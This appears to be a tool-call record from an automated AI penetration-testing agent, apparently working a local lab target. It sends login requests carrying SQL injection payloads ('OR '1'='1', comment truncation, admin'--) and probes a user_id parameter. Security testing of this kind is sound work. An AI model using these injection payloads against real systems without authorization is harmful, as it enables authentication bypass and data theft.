# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_sqli_or","params":{"form":{"username":"test' OR '1'='1"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/"},"reason":"首页 username 布尔注入探针","tool_name":"do_http_request"},{"identifier":"login_sqli_comment","params":{"form":{"username":"test'--"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/"},"reason":"首页 username 注释截断探针","tool_name":"do_http_request"},{"identifier":"login_admin_comment","params":{"form":{"username":"admin'--"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/"},"reason":"尝试以 admin 前缀截断登录条件","tool_name":"do_http_request"},{"identifier":"password_query_userid","params":{"query":{"user_id":"1"},"redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/password/test"},"reason":"观察 GET /password/test 的 user_id 查询参数是否影响渲染","tool_name":"do_http_request"}],"identifier":"login_username_sqli_probe"}
```

